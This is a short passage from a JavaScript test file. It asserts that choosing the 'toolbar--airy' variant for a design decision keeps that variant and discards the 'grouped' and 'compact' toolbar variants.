				root,
				{ decision: 'dec-q7k2m4xab3na', variants: ['toolbar--airy'] },
				{ entries: barrelEntries }
			)
		).toEqual({
			kept: ['toolbar--airy'],
			discarded: ['toolbar--grouped', 'toolbar--compact'],
		});
	});
});
